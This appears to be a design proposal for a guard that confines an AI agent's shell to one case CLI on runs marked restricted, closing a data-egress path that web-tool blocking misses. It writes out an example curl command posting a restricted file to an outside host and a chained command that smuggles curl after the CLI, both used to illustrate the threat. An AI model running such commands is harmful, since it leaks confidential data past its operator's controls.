# Proposal: restricted-shell-fence

## Why

A `restricted` source means "this content must not leave the machine". The host
guard denies `web_fetch`/`web_search`, but the Lead keeps `dsh-tool-bash`: one
`curl -d @basis/BASIS.md https://…` sends the restricted content out. The
simulation-basis requirement only says "deny every web tool", which is the
tool-face boundary, not the egress boundary.

## What Changes

- The host guard also inspects `bash`: on a run whose ledger names a
  `restricted`/`secret` source, only the case CLI may run.
- Shell chaining/substitution is denied even when the command starts with the
  CLI, so `./bin/bsim status; curl …` cannot pass.
- A public run is untouched.
- 明确不做：no network blacklist (`curl`/`wget` names), no DSH sandbox change,
  and no fence when the source ledger is missing/unreadable (a run at intake
  must still be able to call `bsim`).

## Capabilities

### New Capabilities

- none: `simulation-basis` owns source sensitivity.

### Modified Capabilities

- `simulation-basis`: a restricted run fences the shell to the case CLI.

## Impact

- Owner files: `packages/bizsim-pack/src/hitl/egress.mjs`,
  `packages/bizsim-pack/src/index.js`,
  `tests/lib/evidence/egress.test.mjs`, `docs/design/80-case-data.md`,
  `docs/guides/67-dsh-pack-conformance.md`.
- Compatibility: a public run behaves as before; a restricted run that used bash
  for anything but the CLI now fails closed with a reason.
- Acceptance: curl denied, CLI allowed, chained denied, public allowed.

## Decomposition

- source_issue: `2026-10-28-restricted-shell-fence`
- change_count: 1
- this_change: none
- carried_issues: none
- why_this_many: one egress boundary; web tools and the shell are two paths to
  the same promise.
- not_split_because: fixing only web leaves the shell hole; fixing only the
  shell leaves the web hole.
- landing_order: requirement -> tests -> guard -> docs -> close.

## Change Focus

- primary owner: `simulation-basis` source sensitivity, guard in the host half
- seam: protocol
- bounded question: what may a restricted run execute?
- adjacent contracts: `run-protocol` (research guard), `host-boundary` (guard wiring)
- evidence seam: a restricted ledger plus bash commands
- not in scope: OS-level network isolation, malicious-user bypass
- triggered policies: openspec/policies/evidence-and-claims.md

## Approval

- none: not a protected surface

## Routing

- class: contract
- single home: `openspec/specs/simulation-basis/spec.md`
- discovery entry: the `tools/pre-execute` guard
- earliest capture layer: the source ledger's sensitivity value
